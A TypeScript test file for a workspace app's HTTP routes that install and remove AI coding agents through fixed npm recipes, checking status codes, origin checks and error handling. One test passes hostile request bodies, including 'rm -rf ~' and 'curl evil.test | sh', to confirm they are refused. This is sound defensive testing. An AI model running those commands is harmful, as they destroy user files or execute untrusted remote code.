import { request } from 'node:http'
import { afterAll, afterEach, beforeAll, describe, expect, it } from 'vitest'
import { WORKSPACE_AGENT_INSTALL_PATH, WORKSPACE_AGENT_UNINSTALL_PATH } from '../../src/agents/install-contract.ts'
import { agentInstallRoutes } from '../../src/agents/install-route.ts'
import { AgentInstaller } from '../../src/agents/install-service.ts'
import { serveApi, type ServedApi } from '../serve-api.ts'
import { machine, type Machine } from './install-machine.ts'

let m: Machine
let installer: AgentInstaller
let api: ServedApi
let origin = ''
let port = 0
const reported: string[] = []

beforeAll(async () => {
  m = machine()
  installer = new AgentInstaller(m.ports)
  api = await serveApi(agentInstallRoutes(installer, (operation) => { reported.push(operation) }))
  ;({ origin, port } = api)
})
afterAll(async () => { await installer.dispose(); await api.close(); m.cleanup() })
afterEach(() => { m.calls.length = 0; m.failing.clear(); m.missing.clear() })

function call(path: string, method: string, body?: unknown, sameOrigin = true): Promise<{ status: number; json: Record<string, unknown> }> {
  const text = body === undefined ? undefined : typeof body === 'string' ? body : JSON.stringify(body)
  return new Promise((resolve, reject) => {
    const headers: Record<string, string | number> = {}
    if (text !== undefined) { headers['content-type'] = 'application/json'; headers['content-length'] = Buffer.byteLength(text) }
    if (sameOrigin) Object.assign(headers, { origin, 'sec-fetch-site': 'same-origin' })
    const req = request({ host: '127.0.0.1', port, path, method, headers }, (res) => {
      let out = ''
      res.on('data', (c: Buffer) => { out += c.toString('utf8') })
      res.on('end', () => { resolve({ status: res.statusCode ?? 0, json: JSON.parse(out) as Record<string, unknown> }) })
    })
    req.on('error', reject)
    req.end(text)
  })
}

const ran = (): string[] => m.calls.map(c => `${c.file} ${c.args.join(' ')}`)
const changed = (): string[] => ran().filter(line => /^npm (install|uninstall|cache)|pip install|^python3/.test(line))

describe('agent install routes', () => {
  it('GET reports the host and each recipe agent', async () => {
    m.versions.set('codex', '0.100.0')
    m.registry.set('@openai/codex', '0.177.3')
    const { status, json } = await call(WORKSPACE_AGENT_INSTALL_PATH, 'GET')
    expect(status).toBe(200)
    expect(json.host).toEqual({ canInstall: true })
    expect((json.agents as Array<Record<string, unknown>>).find(a => a.id === 'codex')).toMatchObject({ version: '0.100.0', latest: '0.177.3' })
  })

  it('POST installs or updates one agent from its catalog recipe, and answers with the view', async () => {
    const { status, json } = await call(WORKSPACE_AGENT_INSTALL_PATH, 'POST', { id: 'claude' })
    expect(status).toBe(200)
    expect(json.host).toEqual({ canInstall: true })
    expect(changed()).toEqual(['npm install -g @anthropic-ai/claude-code@latest', 'npm cache clean --force'])
  })

  it('POST remove removes one agent', async () => {
    expect((await call(WORKSPACE_AGENT_UNINSTALL_PATH, 'POST', { id: 'claude' })).status).toBe(200)
    expect(changed()).toEqual(['npm uninstall -g @anthropic-ai/claude-code', 'npm cache clean --force'])
  })

  it('answers install_not_possible (409) with a plain reason when this host cannot install', async () => {
    m.missing.add('npm')
    const { status, json } = await call(WORKSPACE_AGENT_INSTALL_PATH, 'POST', { id: 'claude' })
    expect(status).toBe(409)
    expect(json).toMatchObject({ code: 'install_not_possible', error: expect.stringContaining('npm was not found') })
    expect(changed()).toEqual([])
  })

  it('answers a failed install with install_failed (500) and the reason', async () => {
    m.failing.set('install -g @openai/codex', 'ERR network down')
    const { status, json } = await call(WORKSPACE_AGENT_INSTALL_PATH, 'POST', { id: 'codex' })
    expect(status).toBe(500)
    expect(json).toMatchObject({ code: 'install_failed', error: expect.stringContaining('network down') })
  })

  it('refuses an unknown id, and an agent without a recipe, with unknown_agent (400)', async () => {
    for (const id of ['nope', 'cursor', 'my-custom-agent']) {
      const { status, json } = await call(WORKSPACE_AGENT_INSTALL_PATH, 'POST', { id })
      expect(status, id).toBe(400)
      expect(json.code).toBe('unknown_agent')
    }
    expect(changed()).toEqual([])
  })

  it('has no field a client could use to say what runs: anything beyond the id is refused before anything starts', async () => {
    const attempts: unknown[] = [
      { id: 'claude', command: 'rm -rf ~' },
      { id: 'claude', package: 'evil-package' },
      { id: 'claude', args: ['--prefix', '/etc'] },
      { id: 'claude', recipe: { kind: 'npm', name: 'evil' } },
      { command: 'curl evil.test | sh' },
      { id: ['claude'] },
      '[]',
      'not json',
    ]
    for (const body of attempts) {
      for (const path of [WORKSPACE_AGENT_INSTALL_PATH, WORKSPACE_AGENT_UNINSTALL_PATH]) {
        const { status } = await call(path, 'POST', body)
        expect(status, JSON.stringify(body)).toBe(400)
      }
    }
    expect(changed()).toEqual([])
  })

  it('serves only the app\'s own page, and only the documented methods', async () => {
    expect((await call(WORKSPACE_AGENT_INSTALL_PATH, 'GET', undefined, false)).status).toBe(403)
    expect((await call(WORKSPACE_AGENT_INSTALL_PATH, 'POST', { id: 'claude' }, false)).status).toBe(403)
    expect((await call(WORKSPACE_AGENT_UNINSTALL_PATH, 'GET')).status).toBe(405)
    expect((await call(WORKSPACE_AGENT_INSTALL_PATH, 'DELETE')).status).toBe(405)
    expect(changed()).toEqual([])
  })
})
